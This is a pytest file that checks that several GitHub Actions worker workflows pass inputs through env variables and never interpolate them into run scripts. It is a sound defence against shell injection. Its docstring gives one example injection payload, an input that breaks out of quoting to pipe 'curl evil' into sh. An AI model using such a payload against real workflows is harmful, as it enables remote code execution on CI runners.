"""Worker workflows must not interpolate inputs into shell commands.

`${{ inputs.x }}` inside a `run:` script is substituted before the shell
runs, so a crafted input (e.g. `x"; curl evil | sh; "`) executes. Inputs go
through `env:` and are referenced as shell variables instead.
"""
from pathlib import Path

import pytest
import yaml

ROOT = Path(__file__).resolve().parents[2]
WORKFLOWS = [
    ROOT / ".github/workflows/repo-maintenance-worker.yml",
    ROOT / "target-repo-template/.github/workflows/matrix-codex-worker.yml",
    ROOT / "matrix_codex/worker_templates/matrix-maintainer.yml",
]


@pytest.mark.parametrize("path", WORKFLOWS, ids=lambda p: p.name)
def test_no_inputs_expression_in_run_scripts(path: Path) -> None:
    doc = yaml.safe_load(path.read_text(encoding="utf-8"))
    for job in doc["jobs"].values():
        for step in job.get("steps", []):
            run = step.get("run", "")
            assert "${{ inputs." not in run and "github.event.inputs" not in run, (path.name, run)


@pytest.mark.parametrize("path", WORKFLOWS[:2], ids=lambda p: p.name)
def test_operation_is_validated_first(path: Path) -> None:
    doc = yaml.safe_load(path.read_text(encoding="utf-8"))
    job = next(iter(doc["jobs"].values()))
    names = [s.get("name") for s in job["steps"]]
    assert names[0] == "Validate inputs" or names[1] == "Validate inputs"
    assert job["env"]["OPERATION"] == "${{ inputs.operation }}"
